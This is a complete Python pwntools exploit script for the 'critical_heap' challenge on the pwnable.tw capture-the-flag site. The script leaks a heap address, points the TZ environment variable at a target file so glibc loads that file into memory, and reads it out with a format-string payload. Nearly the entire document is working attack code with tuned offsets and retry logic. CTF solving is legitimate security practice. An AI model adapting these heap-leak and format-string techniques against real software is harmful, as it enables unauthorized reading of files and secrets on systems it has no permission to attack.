#!/usr/bin/env python3
from pwn import *
from sys import argv
from pathlib import Path
import re

context.arch = "amd64"
context.log_level = "debug" if args.DEBUG else "info"

ROOT = Path(__file__).resolve().parent
binary = ELF(str(ROOT / 'critical_heap'), checksec=False)
libc = ELF(str(ROOT / 'libc_64.so.6'), checksec=False)

HOST = args.HOST or "chall.pwnable.tw"
PORT = int(args.PORT or 10500)
REMOTE_TARGET = b"/home/critical_heap++/flag"
TARGET = args.FILE.encode() if args.FILE else (
    REMOTE_TARGET if len(argv) >= 2 and argv[1] == "-r" else b"/etc/hostname"
)

def connect():
    if len(argv) >= 2 and argv[1] == "-r":
        return remote(HOST, PORT)
    # The exploit's heap offsets target glibc 2.23.  If a compatible dynamic
    # loader is available, pass it as LOADER=/path/to/ld-linux-x86-64.so.2.
    loader = args.LOADER
    if loader:
        return process(
            [loader, "--library-path", str(ROOT), str(binary.path)],
            env={},
        )
    log.warning(
        "local mode uses the host libc; "
        "use -r or LOADER=... for the glibc-2.23 exploit offsets"
    )
    return process(binary.path, env={})


p = connect()


def choice(number):
    p.sendlineafter(b"Your choice :", str(number).encode())


def create(name, kind, content=None):
    choice(1)
    p.sendlineafter(b"Name of heap:", name)
    p.sendlineafter(b"Your choice :", str(kind).encode())
    if kind == 1:
        if content is None:
            content = b""
        p.sendafter(b"Content of heap :", content)


def show(index):
    choice(2)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    # Consume the prompt's trailing space as well.  Leaving it buffered makes
    # the parser ambiguous.  Put the prompt back so the next top-level action
    # can consume it through the common choice() helper.
    prompt = b"Your choice : "
    output = p.recvuntil(prompt)
    p.unrecv(prompt)
    return output[:-len(prompt)]


def rename(index, name):
    choice(3)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    p.sendafter(b"Name of heap:", name)


def play_system(index, action, *inputs):
    choice(4)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    p.sendlineafter(b"Your choice :", str(action).encode())
    for prompt, value in inputs:
        p.sendlineafter(prompt, value)
    p.sendlineafter(b"Your choice :", b"5")


def play_normal(index, action, content=None):
    choice(4)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    p.sendlineafter(b"Your choice :", str(action).encode())
    if content is not None:
        p.sendlineafter(b"Content :", content)
    p.sendlineafter(b"Your choice :", b"3")


def change_normal(index, content):
    choice(4)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    p.sendlineafter(b"Your choice :", b"2")
    p.sendafter(b"Content :", content)
    output = p.recvuntil(b"Your choice : ")
    p.sendline(b"3")
    return output


def show_normal_output(index):
    choice(4)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    p.sendlineafter(b"Your choice :", b"1")
    output = p.recvuntil(b"Your choice : ")
    p.sendline(b"3")
    return output


def delete(index):
    choice(5)
    p.sendlineafter(b"Index of heap :", str(index).encode())


def leak_heap():
    create(b"a" * 8, 1, b"b" * 0x28)
    show(0)
    create(b"a" * 8, 1, b"b" * 0x28)
    create(b"a" * 8, 1, b"b" * 0x28)
    change_normal(1, b"b" * 0x28)
    output = show(1)
    marker = output.find(b"Content : ")
    if marker < 0:
        log.error("heap leak output missing Content: %r", output)
        raise SystemExit(1)
    content = output[marker + len(b"Content : "):]
    # The pointer is printed as a C string from the struct.  Its first NUL
    # truncates the visible bytes, and the following menu newline must not be
    # included in the integer.
    leak_bytes = content[0x30:].split(b"\n", 1)[0].ljust(8, b"\0")
    if len(leak_bytes) != 8:
        log.error("short heap leak: %r", leak_bytes)
        raise SystemExit(1)
    leak = u64(leak_bytes)
    heap_base = leak - 0x50
    # Reject a false leak before using it to form the TZ/file-read target.
    # The remote service uses a low mapping, but local ASLR may place the
    # heap considerably higher (still in canonical user space).
    if heap_base < 0x400000 or heap_base >= 0x800000000000 or heap_base & 0xfff:
        raise RuntimeError(f"invalid heap leak: {leak:#x}")
    log.success("heap base: %#x", heap_base)
    return heap_base


def read_flag(heap_base):
    # Put the flag pathname in TZ.  glibc's tzset/localtime path reads the
    # file into heap memory, giving the format-string primitive a target.
    # Slots 0, 1 and 2 were used by the heap leak.
    create(b"abcd", 3)  # slot 3
    choice(4)
    p.sendlineafter(b"Index of heap :", b"3")
    p.sendlineafter(b"Your choice :", b"1")
    p.sendlineafter(b"Give me a name for the system heap :", b"TZ")
    p.sendlineafter(
        b"Give me a value for this name :",
        TARGET,
    )
    p.sendlineafter(b"Your choice :", b"5")

    # The next free slot is 4.  Creating a Clock heap calls localtime(), and
    # glibc 2.23's TZ handling loads the file named by TZ into the heap.
    create(b"ghij", 2)  # slot 4

    flag_addr = heap_base + 0x480
    choice(4)
    p.sendlineafter(b"Index of heap :", b"0")
    p.sendlineafter(b"Your choice :", b"2")
    # The Normal content read is exactly 0x28 bytes.  Put the target pointer
    # at the 13th variadic argument, matching the public exploit's layout.
    payload = (b"%x" * 12 + b"%s").ljust(0x20, b"\0") + p64(flag_addr)
    assert len(payload) == 0x28
    p.sendafter(b"Content :", payload)
    p.recvuntil(b"Your choice : ")
    # The submenu prompt was consumed above, so send the action directly.
    p.sendline(b"1")
    flag_output = p.recvuntil(b"Your choice : ")
    match = re.search(rb"FLAG\{[^}]+\}", flag_output)
    if match:
        log.success("read flag: %s", match.group().decode())
    else:
        log.warning("flag marker not found in output: %r", flag_output)
    p.sendline(b"3")
    log.info("requested flag output")
    p.interactive()


def exploit():
    heap_base = leak_heap()
    read_flag(heap_base)


if __name__ == "__main__":
    for attempt in range(5):
        try:
            exploit()
            break
        except (EOFError, RuntimeError) as exc:
            if attempt == 4:
                raise
            log.warning("attempt %d failed: %s; reconnecting", attempt + 1, exc)
            try:
                p.close()
            except Exception:
                pass
            p = connect()

